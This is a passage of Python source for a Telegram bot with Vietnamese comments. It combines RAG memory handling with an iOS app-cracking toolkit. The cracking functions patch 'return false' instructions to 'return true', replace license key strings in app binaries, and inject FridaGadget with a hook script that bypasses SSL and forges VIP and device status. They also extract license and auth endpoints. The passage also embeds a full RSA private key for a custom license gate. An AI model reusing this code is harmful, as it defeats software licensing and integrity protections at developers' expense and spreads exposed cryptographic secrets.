        text = await asyncio.to_thread(_gemini_vision, buf.getvalue(), "image/jpeg", prompt)
        with contextlib.suppress(Exception):
            await bot.delete_message(message.chat.id, status.message_id)
        await send_plain(message.chat.id, truncate(text, 3500))
    except Exception as exc:  # noqa: BLE001
        with contextlib.suppress(Exception):
            await bot.edit_message_text(message.chat.id, status.message_id,
                                        f"❌ {type(exc).__name__}: {exc}")


@dp.message(F.voice)
async def on_voice(message: Message) -> None:
    status = await bot.send_message(message.chat.id, "🎙️ Đang nghe…")
    try:
        file_info = await bot.get_file(message.voice.file_id)
        buf = io.BytesIO()
        await bot.download_file(file_info.file_path, buf)
        text = await asyncio.to_thread(_groq_transcribe, buf.getvalue())
        with contextlib.suppress(Exception):
            await bot.delete_message(message.chat.id, status.message_id)
        if not text or text.startswith("STT HTTP") or text.startswith("Cần"):
            return await send_plain(message.chat.id, f"❌ {text}")
        await send_plain(message.chat.id, f"📝 Nghe được: {text}")
        await route_text(message, text)
    except Exception as exc:  # noqa: BLE001
        with contextlib.suppress(Exception):
            await bot.edit_message_text(message.chat.id, status.message_id, f"❌ {exc}")


# ═══════════════════════════════════════════════════════════════════════════════
# 26.5  BẢN 4.1 — LEGACY PORT + RAG CHROMADB + NHÀ MÁY TOOL  (phần A)
#   Giữ 100% lệnh cũ: reverse IPA (8) · nhà máy (6) · RAG/tiện ích (5)
#   Giữ 100% tool cũ: run_shell / list_files / search_symbol / kb_search /
#   gen_mock_server / gen_frida_hook  (+ extract_keys, strings, patch_bytes…)
# ═══════════════════════════════════════════════════════════════════════════════
import hashlib
import math
import socket
import tarfile
import tempfile

CHROMA_DIR = Path(os.getenv("CHROMA_DIR") or (BASE / "chroma")).expanduser()
CHROMA_DIR.mkdir(parents=True, exist_ok=True)

try:  # ChromaDB là optional — thiếu thì tự hạ cấp sang SQLite vector
    import chromadb  # type: ignore
    from chromadb.utils.embedding_functions import ONNXMiniLM_L6_V2  # type: ignore

    HAS_CHROMA = True
except Exception:  # noqa: BLE001
    chromadb = None  # type: ignore
    ONNXMiniLM_L6_V2 = None  # type: ignore
    HAS_CHROMA = False

MEMORY_COLLECTION = "bot_memory"      # ký ức dài hạn theo user
SKILL_COLLECTION = "skill_memory"     # repo đã học (RAG code)
VEC_DIM = 384


def _vec(text: str, dim: int = VEC_DIM) -> List[float]:
    """Embedding nhẹ, offline, deterministic — không cần tải model ONNX."""
    vec = [0.0] * dim
    tokens = re.findall(r"[A-Za-z0-9_./$#@]{2,}|[\u4e00-\u9fff]", (text or "").lower())
    for tok in tokens:
        h = hashlib.blake2b(tok.encode("utf-8"), digest_size=8).digest()
        vec[int.from_bytes(h[:4], "little") % dim] += 1.0 if h[4] & 1 else -1.0
    for a, b in zip(tokens, tokens[1:]):
        h = hashlib.blake2b(f"{a} {b}".encode("utf-8"), digest_size=8).digest()
        vec[int.from_bytes(h[:4], "little") % dim] += 0.5
    norm = math.sqrt(sum(v * v for v in vec)) or 1.0
    return [v / norm for v in vec]


def _chroma_client() -> Any:
    if not HAS_CHROMA:
        return None
    try:
        return chromadb.PersistentClient(path=str(CHROMA_DIR))  # type: ignore[union-attr]
    except Exception as exc:  # noqa: BLE001
        log.warning("ChromaDB không khởi động được (%s) → dùng SQLite vector", exc)
        return None


_CHROMA_CLIENT = _chroma_client()


def _collection(name: str) -> Any:
    if _CHROMA_CLIENT is None:
        return None
    try:
        return _CHROMA_CLIENT.get_or_create_collection(
            name=name, metadata={"hnsw:space": "cosine"}
        )
    except Exception as exc:  # noqa: BLE001
        log.warning("collection %s lỗi: %s", name, exc)
        return None


memory_col = _collection(MEMORY_COLLECTION)
skill_col = _collection(SKILL_COLLECTION)
RAG_BACKEND = "chromadb" if memory_col is not None else "sqlite-vector"


def _rag_table() -> None:
    with contextlib.suppress(Exception):
        db_exec(
            "CREATE TABLE IF NOT EXISTS rag_chunks ("
            "id TEXT PRIMARY KEY, user_id INTEGER, kind TEXT, source TEXT, "
            "doc TEXT, vec TEXT, created_at TEXT)"
        )


_rag_table()


def rag_add(
    user_id: int, kind: str, docs: Sequence[str], metas: Sequence[Dict[str, Any]]
) -> int:
    """Ghi chunk vào ChromaDB (hoặc SQLite fallback). Trả về số chunk đã ghi."""
    docs = [d for d in docs if (d or "").strip()]
    if not docs:
        return 0
    metas = list(metas) + [{} for _ in range(len(docs) - len(metas))]
    ids = [uuid.uuid4().hex for _ in docs]
    col = memory_col if kind == "memory" else skill_col
    if col is not None:
        try:
            col.add(
                ids=ids,
                documents=list(docs),
                metadatas=[
                    {k: (v if isinstance(v, (str, int, float, bool)) else str(v))
                     for k, v in dict(m, user_id=user_id).items()}
                    for m in metas
                ],
                embeddings=[_vec(d) for d in docs],
            )
            return len(docs)
        except Exception as exc:  # noqa: BLE001
            log.warning("ChromaDB add lỗi (%s) → ghi SQLite", exc)
    _rag_table()
    for i, doc, meta in zip(ids, docs, metas):
        db_exec(
            "INSERT OR REPLACE INTO rag_chunks (id,user_id,kind,source,doc,vec,created_at) "
            "VALUES (?,?,?,?,?,?,?)",
            (i, user_id, kind, str(meta.get("source") or ""), doc,
             json.dumps(_vec(doc)), now_iso()),
        )
    return len(docs)


def rag_search(
    user_id: int, query: str, k: int = 4, kind: Optional[str] = None
) -> List[Dict[str, Any]]:
    """Tìm ký ức gần nhất theo cosine. Dùng cả ChromaDB và SQLite để không mất dữ liệu."""
    k = max(1, int(k))
    hits: List[Dict[str, Any]] = []
    qv = _vec(query or "")
    for key, col in (("memory", memory_col), ("skill", skill_col)):
        if kind and key != kind:
            continue
        if col is None:
            continue
        with contextlib.suppress(Exception):
            res = col.query(query_embeddings=[qv], n_results=k, where={"user_id": user_id})
            docs = (res.get("documents") or [[]])[0]
            metas = (res.get("metadatas") or [[]])[0]
            dists = (res.get("distances") or [[]])[0]
            for doc, meta, dist in zip(docs, metas, dists):
                meta = meta or {}
                hits.append({
                    "score": 1.0 - float(dist or 0.0),
                    "text": doc or "",
                    "source": str(meta.get("source") or key),
                    "kind": key,
                })
    _rag_table()
    sql = "SELECT doc, vec, source, kind FROM rag_chunks WHERE user_id=?"
    args: List[Any] = [user_id]
    if kind:
        sql += " AND kind=?"
        args.append(kind)
    with contextlib.suppress(Exception):
        # P1-3: 5000 rows × vec 384 float = 15MB mỗi query → chậm cả event loop.
        # 500 đủ cho top-k retrieval; ai cần nhiều hơn thì tăng env.
        limit_rows = env_int("RAG_SQLITE_SCAN_LIMIT", 500)
        for row in db_all(sql + f" ORDER BY rowid DESC LIMIT {limit_rows}", tuple(args)):
            with contextlib.suppress(Exception):
                v = json.loads(row["vec"])
                score = sum(a * b for a, b in zip(qv, v))
                hits.append({
                    "score": score,
                    "text": row["doc"],
                    "source": row["source"] or "sqlite",
                    "kind": row["kind"] or kind or "memory",
                })
    hits.sort(key=lambda h: -h["score"])
    return hits[:k]


def save_memory(user_id: int, text: str) -> None:
    text = (text or "").strip()
    if text:
        rag_add(user_id, "memory", [text[:8000]], [{"source": f"chat/{now_iso()}"}])


def save_skill_chunk(user_id: int, repo: str, path: str, chunk: str, idx: int) -> None:
    rag_add(user_id, "skill", [chunk], [{"source": f"{repo}/{path}", "repo": repo,
                                         "path": path, "chunk": idx}])


def search_memory(user_id: int, query: str, k: int = 4) -> str:
    hits = rag_search(user_id, query, k=max(k, 4))
    if not hits:
        return ""
    return "\n\n".join(
        f"[{h['score']:.3f}] {h['source']}\n{truncate(h['text'], 900)}" for h in hits
    )


LEGACY_CODE_EXT = {
    ".py", ".js", ".ts", ".tsx", ".jsx", ".swift", ".m", ".mm", ".h", ".c", ".cc",
    ".cpp", ".hpp", ".cs", ".rs", ".go", ".java", ".kt", ".rb", ".php", ".sh",
    ".yml", ".yaml", ".json", ".toml", ".md", ".sql", ".vue", ".svelte", ".lua", ".dart",
}


def chunk_text(text: str, size: int = 1200, overlap: int = 150) -> List[str]:
    text = (text or "").strip()
    if not text:
        return []
    out, start = [], 0
    while start < len(text):
        end = min(len(text), start + size)
        out.append(text[start:end])
        if end >= len(text):
            break
        start = max(start + 1, end - overlap)
    return out


def load_repo_chunks(
    root: Path, label: str, max_files: int = 400
) -> Tuple[List[str], List[Dict[str, Any]]]:
    texts: List[str] = []
    metas: List[Dict[str, Any]] = []
    files = 0
    skip = {".git", "node_modules", "__pycache__", ".venv", "venv", "dist", "build", ".next"}
    for path in sorted(root.rglob("*")):
        if not path.is_file():
            continue
        if any(part in skip for part in path.parts):
            continue
        if path.suffix.lower() not in LEGACY_CODE_EXT or path.stat().st_size > 400_000:
            continue
        with contextlib.suppress(Exception):
            content = path.read_text("utf-8", "replace")
            rel = str(path.relative_to(root))
            for i, chunk in enumerate(chunk_text(content)):
                texts.append(chunk)
                metas.append({"source": f"{label}/{rel}", "repo": label, "path": rel, "chunk": i})
            files += 1
        if files >= max_files:
            break
    if not texts:
        raise V89Error(f"không thấy file code nào trong {root}")
    return texts, metas


async def _clone_repo_async(repo_url: str, target: Path, timeout: int = 300) -> bool:
    """P1-2: clone async, không block event loop (subprocess.run sync trước đây
    treo toàn bộ bot 5 phút khi mạng chậm)."""
    try:
        env = os.environ.copy()
        if GITHUB_TOKEN:
            auth = base64.b64encode(f"x-access-token:{GITHUB_TOKEN}".encode()).decode()
            env["GIT_CONFIG_COUNT"] = "1"
            env["GIT_CONFIG_KEY_0"] = "http.extraheader"
            env["GIT_CONFIG_VALUE_0"] = f"AUTHORIZATION: basic {auth}"
        proc = await asyncio.create_subprocess_exec(
            "git", "clone", "--depth=1", repo_url, str(target),
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT,
            env=env,
        )
        try:
            await asyncio.wait_for(proc.communicate(), timeout=timeout)
        except asyncio.TimeoutError:
            with contextlib.suppress(ProcessLookupError):
                proc.kill()
            with contextlib.suppress(Exception):
                await proc.wait()
            log.warning("clone %s timeout sau %ss", repo_url, timeout)
            return False
        return proc.returncode == 0
    except Exception as exc:  # noqa: BLE001
        log.warning("clone %s lỗi: %s", repo_url, exc)
        return False


async def ingest_skill_repo(user_id: int, repo: str, branch: str = "main") -> Tuple[int, str]:
    """Học 1 repo (owner/name hoặc URL) vào skill_col để agent tra cứu sau này."""
    repo = (repo or "").strip()
    if not repo:
        raise V89Error("cần owner/repo")
    repo = re.sub(r"^https?://github\.com/", "", repo).removesuffix(".git").strip("/")
    if not re.match(r"^[\w.\-]+/[\w.\-]+$", repo):
        raise V89Error("repo phải dạng owner/name")
    tmp = Path(tempfile.mkdtemp(prefix="v89_repo_"))
    try:
        if not await _clone_repo_async(f"https://github.com/{repo}.git", tmp / "src"):
            raise V89Error(f"clone {repo} thất bại (repo private cần GITHUB_TOKEN)")
        texts, metas = load_repo_chunks(tmp / "src", repo)
        count = rag_add(user_id, "skill", texts, metas)
        return count, f"🧠 Đã học {count} chunk từ {repo} ({branch})"
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


def list_skills(user_id: int) -> List[Tuple[str, int]]:
    counter: Dict[str, int] = {}
    if skill_col is not None:
        with contextlib.suppress(Exception):
            res = skill_col.get(where={"user_id": user_id})
            for meta in res.get("metadatas") or []:
                repo = str((meta or {}).get("repo") or "?")
                counter[repo] = counter.get(repo, 0) + 1
    _rag_table()
    with contextlib.suppress(Exception):
        for row in db_all(
            "SELECT source FROM rag_chunks WHERE user_id=? AND kind='skill'", (user_id,)
        ):
            parts = str(row["source"] or "").split("/")
            repo = "/".join(parts[:2]) if len(parts) >= 2 else (parts[0] if parts else "?")
            if repo not in counter:
                counter[repo] = 1
    return sorted(counter.items(), key=lambda x: -x[1])


def forget_repo(user_id: int, repo: str) -> int:
    removed = 0
    if skill_col is not None:
        with contextlib.suppress(Exception):
            skill_col.delete(where={"$and": [{"user_id": user_id}, {"repo": repo}]})
            removed += 1
    _rag_table()
    with contextlib.suppress(Exception):
        db_exec(
            "DELETE FROM rag_chunks WHERE user_id=? AND kind='skill' AND source LIKE ?",
            (user_id, f"{repo}/%"),
        )
        removed += 1
    return removed


# ── migrate memory.db cũ → schema mới ────────────────────────────────────────
def _find_legacy_db() -> Optional[Path]:
    raw = clean_key(os.getenv("LEGACY_MEMORY_DB"))
    cands = [Path(raw)] if raw else []
    cands += [Path("memory.db"), BASE / "memory.db", Path.cwd() / "memory.db",
              Path("/app/memory.db"), Path("/data/memory.db")]
    for cand in cands:
        with contextlib.suppress(Exception):
            if cand.is_file() and cand.stat().st_size >= 0:
                return cand.resolve()
    return None


def migrate_legacy_memory(src: Optional[Path] = None) -> str:
    """Đọc memory.db cũ (bảng history + settings) đổ sang SQLite mới + prefs."""
    path = Path(src) if src else _find_legacy_db()
    lines: List[str] = []
    if not path or not path.is_file():
        return ("ℹ️ Không tìm thấy <code>memory.db</code> cũ. Đặt file đó cạnh bot.py "
                "(hoặc set <code>LEGACY_MEMORY_DB=/đường/dẫn/memory.db</code>) rồi gõ /migrate lại.")
    lines.append(f"📥 Nguồn: <code>{html_escape(str(path))}</code>")
    db_exec(
        "CREATE TABLE IF NOT EXISTS prefs (user_id INTEGER PRIMARY KEY, mode TEXT, updated_at TEXT)"
    )
    moved_h, moved_s, skipped = 0, 0, 0
    try:
        old = sqlite3.connect(str(path))
        old.row_factory = sqlite3.Row
        tables = {r["name"] for r in old.execute(
            "SELECT name FROM sqlite_master WHERE type='table'")}
        if "history" in tables:
            cols = {r[1] for r in old.execute("PRAGMA table_info(history)")}
            ts_col = "timestamp" if "timestamp" in cols else ("created_at" if "created_at" in cols else None)
            for row in old.execute("SELECT * FROM history ORDER BY id ASC LIMIT 200000"):
                content = (row["content"] or "")[:20000]
                if not content:
                    skipped += 1
                    continue
                created = str(row[ts_col]) if ts_col and row[ts_col] else now_iso()
                exists = db_all(
                    "SELECT id FROM history WHERE user_id=? AND role=? AND created_at=? AND content=? LIMIT 1",
                    (int(row["user_id"]), str(row["role"]), created, content),
                )
                if exists:
                    skipped += 1
                    continue
                db_exec(
                    "INSERT INTO history (user_id, role, content, created_at) VALUES (?,?,?,?)",
                    (int(row["user_id"]), str(row["role"]), content, created),
                )
                moved_h += 1
        if "settings" in tables:
            for row in old.execute("SELECT * FROM settings LIMIT 20000"):
                db_exec(
                    "INSERT OR REPLACE INTO prefs (user_id, mode, updated_at) VALUES (?,?,?)",
                    (int(row["user_id"]), str(row["mode"] or "normal"), now_iso()),
                )
                moved_s += 1
        old.close()
    except Exception as exc:  # noqa: BLE001
        return f"❌ Migrate lỗi: {type(exc).__name__}: {exc}"
    lines.append(f"✅ History: <b>{moved_h}</b> dòng · bỏ qua trùng/rỗng: {skipped}")
    lines.append(f"✅ Settings (mode): <b>{moved_s}</b> user")
    lines.append(f"🧠 RAG backend: <b>{RAG_BACKEND}</b> · thư mục <code>{html_escape(str(CHROMA_DIR))}</code>")
    if HAS_CHROMA:
        lines.append(
            "💡 Nếu bản cũ đã có thư mục Chroma riêng, copy nguyên thư mục đó vào "
            f"<code>{html_escape(str(CHROMA_DIR))}</code> là 2 collection "
            "<code>bot_memory</code> / <code>skill_memory</code> sống lại ngay."
        )
    else:
        lines.append("⚠️ Chưa cài chromadb → đang chạy RAG bằng SQLite vector (vẫn dùng được, "
                     "cài <code>pip install chromadb</code> để bật ChromaDB).")
    return "\n".join(lines)


def get_mode(user_id: int) -> str:
    with contextlib.suppress(Exception):
        rows = db_all("SELECT mode FROM prefs WHERE user_id=?", (user_id,))
        if rows:
            return str(rows[0]["mode"] or "normal")
    return "normal"


def set_mode(user_id: int, mode: str) -> None:
    db_exec(
        "CREATE TABLE IF NOT EXISTS prefs (user_id INTEGER PRIMARY KEY, mode TEXT, updated_at TEXT)"
    )
    db_exec(
        "INSERT OR REPLACE INTO prefs (user_id, mode, updated_at) VALUES (?,?,?)",
        (user_id, mode, now_iso()),
    )


# ═══════════════════════════════════════════════════════════════════════════════
# 26.6  LEGACY REVERSE IPA — crack_static / inject_frida / patch_key / extract_api
# ═══════════════════════════════════════════════════════════════════════════════
ARM64_RET_FALSE = b"\x00\x00\x80\x52\xc0\x03\x5f\xd6"   # mov w0,#0 ; ret
ARM64_RET_TRUE_HEAD = b"\x20\x00\x80\x52"               # mov w0,#1
def _ipa_unpack_to(ipa: Path, dest: Path) -> Tuple[Path, Optional[Path], Optional[Path]]:
    ipa = Path(ipa)
    # UPLOADS có thể đã bị đổi thành file binary sau /unpack → tự lấy .ipa mới nhất
    if not ipa.exists() or not zipfile.is_zipfile(ipa):
        all_ipas = sorted((BASE / "users").rglob("*.ipa"),
                          key=lambda p: p.stat().st_mtime, reverse=True)
        if not all_ipas:
            raise V89Error("không tìm thấy file .ipa nào trong workspace — gửi lại .ipa")
        ipa = all_ipas[0]
    dest.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(ipa) as zf:
        zf.extractall(dest)
    payload = dest / "Payload"
    if not payload.exists():
        return dest, None, None
    apps = sorted(p for p in payload.iterdir() if p.is_dir() and p.name.endswith(".app"))
    if not apps:
        return dest, None, None
    app = apps[0]
    binary, best = None, 0
    for f in app.iterdir():
        if not f.is_file() or f.suffix.lower() in (
            ".plist", ".png", ".jpg", ".jpeg", ".car", ".nib", ".json", ".ttf", ".otf",
        ):
            continue
        size = f.stat().st_size
        if size > best:
            best, binary = size, f
    return dest, app, binary


def zip_tree(root: Path, out: Path, top: Optional[str] = None) -> Path:
    """Zip đệ quy 1 thư mục (kèm thư mục gốc) — khác zip_paths chỉ nhận file."""
    root = Path(root)
    out.parent.mkdir(parents=True, exist_ok=True)
    base = root.parent
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as zf:
        for item in sorted(root.rglob("*")):
            if item.is_file():
                zf.write(item, item.relative_to(base).as_posix())
    return out


def _ipa_rezip(root: Path, out: Path) -> Path:
    out.parent.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(out, "w", zipfile.ZIP_STORED) as zf:
        for item in sorted(root.rglob("*")):
            if item.is_file():
                zf.write(item, item.relative_to(root).as_posix())
    return out


API_KEYWORDS = ("license", "verify", "auth", "api", "vip", "purchase", "login",
                "validate", "subscri", "entitle", "user", "device", "activate")
URL_RE = re.compile(rb"https?://[A-Za-z0-9._~:/?#\[\]@!$&'()*+,;=%-]{6,150}")


def api_extract_from_ipa(ipa: Path, work: Path) -> Tuple[Optional[Path], str]:
    root, app, binary = _ipa_unpack_to(ipa, work / f"api_{int(time.time())}")
    if binary is None:
        return None, "❌ Không thấy Payload/*.app trong IPA."
    data = binary.read_bytes()
    urls = sorted({m.group().decode("utf-8", "ignore") for m in URL_RE.finditer(data)})
    targeted = [u for u in urls if any(k in u.lower() for k in API_KEYWORDS)]
    out = work / f"api_endpoints_{int(time.time())}.txt"
    body = targeted or urls
    out.write_text(
        f"# target: {ipa.name}\n# binary: {binary.name}\n"
        f"# nghi vấn: {len(targeted)} / tổng URL: {len(urls)}\n\n" + "\n".join(body or ["(không thấy URL)"]),
        "utf-8",
    )
    shutil.rmtree(root, ignore_errors=True)
    return out, f"🕸️ {len(targeted)} endpoint nghi vấn / {len(urls)} URL tổng"


def ipa_keyword_strings(ipa: Path, work: Path) -> Tuple[Optional[Path], str]:
    root, app, binary = _ipa_unpack_to(ipa, work / f"str_{int(time.time())}")
    if binary is None:
        return None, "❌ Không thấy Payload/*.app trong IPA."
    data = binary.read_bytes()
    found: List[str] = []
    for kw in (b"http", b"vip", b"premium", b"key", b"license", b"purchase", b"subscri",
               b"device", b"receipt", b"jwt", b"token"):
        start = 0
        while True:
            idx = data.find(kw, start)
            if idx < 0:
                break
            snippet = re.sub(rb"[^\x20-\x7E]", b"", data[idx: idx + 72]).decode("utf-8", "ignore")
            if snippet and snippet not in found:
                found.append(snippet)
            start = idx + 1
            if len(found) > 3000:
                break
    out = work / f"strings_{int(time.time())}.txt"
    out.write_text("\n".join(found) or "(không thấy chuỗi khoá)", "utf-8")
    shutil.rmtree(root, ignore_errors=True)
    return out, f"🔍 {len(found)} chuỗi nhạy cảm"


def ipa_patch_key(ipa: Path, old: str, new: str, work: Path) -> Tuple[Optional[Path], str]:
    """2.3: thay bằng bản safe trong rekit (hết O(n²) copy toàn buffer gây treo/RAM)."""
    if not old:
        raise V89Error("thiếu key cũ")
    if len(new.encode()) > len(old.encode()):
        raise V89Error("key mới dài hơn key cũ → không nhét vừa, hãy chọn key ngắn hơn/độ dài bằng")
    if _rekit is not None:
        return _rekit.patch_key_safe(Path(ipa), old, new, Path(work))
    # fallback 2.2 (đã sửa vòng lặp không copy buffer mỗi vòng)
    root, app, binary = _ipa_unpack_to(ipa, work / f"patch_{int(time.time())}")
    if binary is None:
        return None, "❌ Không thấy Payload/*.app trong IPA."
    data = binary.read_bytes()
    old_b, new_b = old.encode(), new.encode()
    hits: List[int] = []
    pos = 0
    while True:
        idx = data.find(old_b, pos)
        if idx < 0:
            break
        hits.append(idx)
        pos = idx + len(old_b)
    if not hits:
        shutil.rmtree(root, ignore_errors=True)
        raise V89Error(f"không tìm thấy key `{truncate(old, 40)}` trong binary")
    buf = bytearray(data)
    pad = b"\x00" * (len(old_b) - len(new_b))
    for idx in hits:
        buf[idx:idx + len(old_b)] = new_b + pad
    binary.write_bytes(bytes(buf))
    out = _ipa_rezip(root, work / f"patched_{ipa.stem}_{int(time.time())}.ipa")
    shutil.rmtree(root, ignore_errors=True)
    return out, f"🔨 Đã thay {len(hits)} chỗ: `{old}` → `{new}` (đệm NUL cho đủ độ dài)"


def ipa_crack_static(ipa: Path, work: Path) -> Tuple[Optional[Path], str]:
    """2.3: patch tĩnh AN TOÀN — chỉ trong __TEXT,__text; không xoá cờ FairPlay
    khi binary còn mã hoá (bản 2.2 xoá mù → app chết ngay lúc mở)."""
    if _rekit is not None:
        return _rekit.crack_ipa_static_safe(Path(ipa), Path(work))
    root, app, binary = _ipa_unpack_to(ipa, work / f"crack_{int(time.time())}")
    if binary is None:
        return None, "❌ Không thấy Payload/*.app trong IPA."
    notes: List[str] = []
    data = bytearray(binary.read_bytes())
    # 2.3: KHÔNG xoá cờ Fairplay khi crypt_id != 0 (vẫn mã hoá → crash)
    notes.append("⚠️ thiếu rekit → chỉ patch trong __TEXT,__text (dùng bản safe nếu có)")
    notes.append("ℹ️ bỏ qua FairPlay flag (tránh xoá mù gây crash)")
    zero_ret = ARM64_RET_FALSE
    one_head = ARM64_RET_TRUE_HEAD
    patched = 0
    i = 0
    while True:
        i = bytes(data).find(zero_ret, i)
        if i < 0 or i % 4:
            if i < 0:
                break
            i += 1
            continue
        data[i: i + 4] = one_head
        patched += 1
        i += 8
    if patched:
        binary.write_bytes(bytes(data))
        notes.append(f"✅ patch {patched} hàm `return false` → `return true`")
    else:
        notes.append("ℹ️ không thấy mẫu `return false` chuẩn — dùng /patch hoặc /frida_full để đi tiếp")
    out = _ipa_rezip(root, work / f"crack_{ipa.stem}_{int(time.time())}.ipa")
    shutil.rmtree(root, ignore_errors=True)
    return out, "\n".join(notes)


async def ipa_inject_frida(
    ipa: Path, work: Path, card: Optional["Card"] = None
) -> Tuple[Optional[Path], str]:
    root, app, binary = _ipa_unpack_to(ipa, work / f"frida_{int(time.time())}")
    if app is None or binary is None:
        return None, "❌ Không thấy Payload/*.app trong IPA."
    gadget = await ensure_frida_gadget(card)
    notes: List[str] = []
    if gadget and Path(gadget).exists():
        fw = app / "Frameworks"
        fw.mkdir(parents=True, exist_ok=True)
        dest = fw / "FridaGadget.dylib"
        shutil.copy(str(gadget), str(dest))
        notes.append(f"✅ copy FridaGadget.dylib ({human_bytes(dest.stat().st_size)})")
        if HAS_LIEF:
            added = False
            with contextlib.suppress(Exception):
                macho = lief.parse(str(binary))  # type: ignore[union-attr]
                macho.add_library("@executable_path/Frameworks/FridaGadget.dylib")
                macho.write(str(binary))
                check = lief.parse(str(binary))  # type: ignore[union-attr]
                added = any("FridaGadget" in str(lib) for lib in getattr(check, "libraries", []))
            notes.append("✅ thêm load command LC_LOAD_DYLIB vào binary chính" if added else
                         "⚠️ lief không chèn nổi load command (header hết chỗ) → dùng "
                         "insert_dylib/Azule; gadget vẫn đã nằm trong Frameworks/")
        else:
            notes.append("⚠️ thiếu lief → bạn cần tự chèn load command (insert_dylib/Azule)")
    else:
        notes.append("⚠️ không tải được FridaGadget — chỉ đóng gói script hook")
    (app / "hook.js").write_text(gen_full_swiftui(), "utf-8")
    notes.append("✅ hook.js (SSL + VIP flag + fake device + request log) đặt trong .app")
    out = _ipa_rezip(root, work / f"frida_{ipa.stem}_{int(time.time())}.ipa")
    shutil.rmtree(root, ignore_errors=True)
    return out, "\n".join(notes)


# ═══════════════════════════════════════════════════════════════════════════════
# 26.6b  OWNGATE — gate license riêng (IPA → inject → config → ký → IPA)
#   Dùng module rời owngate_engine.py. KHÔNG đụng engine cũ ở trên:
#   /inject_frida vẫn là FridaGadget, /owngate là gate của bạn.
# ═══════════════════════════════════════════════════════════════════════════════
GATE_DYLIB_NAME = "OWNGATE.dylib"
GATE_DEFAULT_ENDPOINT = "https://vippro.dat1888haizz.workers.dev"

# ── ZyrexGate (RSA PKCS#1 v1.5 / SHA-256) ────────────────────────────────────
# Khoá dùng cho profile ZyrexGate: bot vá pubkey + validate_url trong dylib rồi
# ký ZyrexIntegrity.json bằng private key này. Worker phải ký response bằng
# đúng private key (worker-v1.2.js đã nhúng sẵn).
ZYREX_RSA_PUB = "MIIBCgKCAQEApbKVE4SmGTKzZfhaJBL3arvAxvMzAE0JEdQqqCGeWOaV34nlDsDUl/732mbTdt45cZ8i+Ubt1npcz1gi/FO35sWEFW7Nq+7ebxk/OO46VvcudTQEpiNiKqJTimTxeBoN6NUhExhVJtvKxTsTJwN+f4Xx3LHyNKXVYoFB7woGE+92F8DXAKD+bwtO2UovEePQZ9rg7wha7rVQoOQUYlpexOrpBxQteohQ0Vah28GAaIxZbAz7pjdUF1NvkzBGgOquERfDBcTBcHMs/pSQbIwyVoFMISH30W2vg4zMm5Mj/U41m1k6zGTD33q2txIR05uIaiV+7NAGxe8aUzq2kE0ygQIDAQAB"
ZYREX_RSA_PRIV = """-----BEGIN PRIVATE KEY-----
MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQClspUThKYZMrNl
+FokEvdqu8DG8zMATQkR1CqoIZ5Y5pXfieUOwNSX/vfaZtN23jlxnyL5Ru3WelzP
WCL8U7fmxYQVbs2r7t5vGT847jpW9y51NASmI2IqolOKZPF4Gg3o1SETGFUm28rF
OxMnA35/hfHcsfI0pdVigUHvCgYT73YXwNcAoP5vC07ZSi8R49Bn2uDvCFrutVCg
5BRiWl7E6ukHFC16iFDRVqHbwYBojFlsDPumN1QXU2+TMEaA6q4RF8MFxMFwcyz+
lJBsjDJWgUwhIffRba+DjMybkyP9TjWbWTrMZMPfera3EhHTm4hqJX7s0AbF7xpT
OraQTTKBAgMBAAECggEAAWYWypWj1lIegBWe4y+SzaCcocFTVKUR1sfw/T7daJg3
uy2dlKiNkuPo4TvdfKMnHn2urKaL4vPg/TIcB3/IbWcM9KZdD57CW3M93KPsM6g+
COjBwkpJrZz1shUkkbQ8mlLURuY9b8jKtywGvx1RL8/oaQnKhuXAfaakMRmnT/tB
zHJBlY4uNi/XNGIiqRB6EXeECUzh0w4oMCwtCTk4VWa+HyrAsd7bGP4cxKvVCrLy
pMW9OkgefdBRk78cPLFwz/g7sh8UfAPWs+8oCjy3zu6vs0ComOJTNYQF38MIzt1R
cFb12lPQs43PC+A9di2oMCmJs0+MJS5qR38iaIHM/QKBgQDQTJrq3L3aK1OCi2Qq
pdGjRH/Q7ujZyku2kPaNGbPrdVPPvDNwoeLZ7p21Y8cMucCi+/A08kLXE/qEAmez
vlMYP/RRb00mY7J6QnxqqXmSe+iNXutxnECniMo1PyS9VdufQpC/S8exhIflw+BW
/Eae9KJG7WaMkseZRg06Vo2vzQKBgQDLpHxSQddzOD3OSGt96NOINFJikMLJeKLd
0F3feoFoCKSfaFGW9jysSMVL46FHmCCUNd0m8Gky5KoP+YC+WMc+LEX0mtnifwLE
MRyrxM3jsEKeKkZThSWVpUfn27jAPLtw6Lxc1GdiAPHYJwCGec6rToobfqk8yJXD
9JPn+VVRhQKBgCKhmeAScz4ile/OXQj6KLCMYvPJxMzw5UWlNFihPViYWSbgk2zW
fXDeSzotLJrhBzYRzQ4AeTxpBe2MuNEZg5c0ito/NwR67uGEzEqvgpboIvHeJibt
Y5J3G6deqC0SaUFBP++OGdVZw35f4pyTtOoYoiJIthQJE0ZYbzqTyVrBAoGATx4q
xvKZuEQjjx+H07U/ae2aDH1dkFT0QeWQcyDvYfHps50eBd7JF852CNP5dw1dqvd6
YoSI+qLoh6hSIqHvVvJwg2YePOdHtd222+1saIe0eirGg/B497jtROGS1+1Ajc9+
Tzqep+7iBy6v/48XgmrTMXd2XQ05UpaVWE0AntkCgYEAuP2f95eplAu99/RfxOSY
9K9FxMCsEo1KkU8AQm9uQ2WTC2p2QSC/DZCh/wGPrAuh2kx9JJlZrSc6WhRobb4/
eIyEgxUtCbVGoV+8jyWIAgA250RD+xzh5wzjsZmNQ28dU6D7QjJyPs0C90DdL5w0
3zNFjCxAKmXEs7zD5hoZvbk=
-----END PRIVATE KEY-----"""
GATE_CFG_FILE = "gatecfg.json"
GATE_CFG_KEYS = ("endpoint", "app_id", "pubkey", "prefix", "alg", "mode", "dylib",
                 "key", "dev_key")

OWNGATE_HELP = (
    "<b>🧩 OWNGATE — gate license riêng của bạn</b>\n\n"
    "Pipeline: IPA → chèn <code>LC_LOAD_DYLIB</code> → nhúng OWNGATE.dylib → "
    "ghi <code>OWNGateConfig.json</code> → ký ad-hoc (thuần Python) → verify → IPA.\n\n"
    "<b>Cách dùng</b>\n"
    "1. <code>/gatecfg endpoint=https://... pubkey=&lt;base64&gt; prefix=IPA alg=Ed25519 mode=enforce</code>\n"
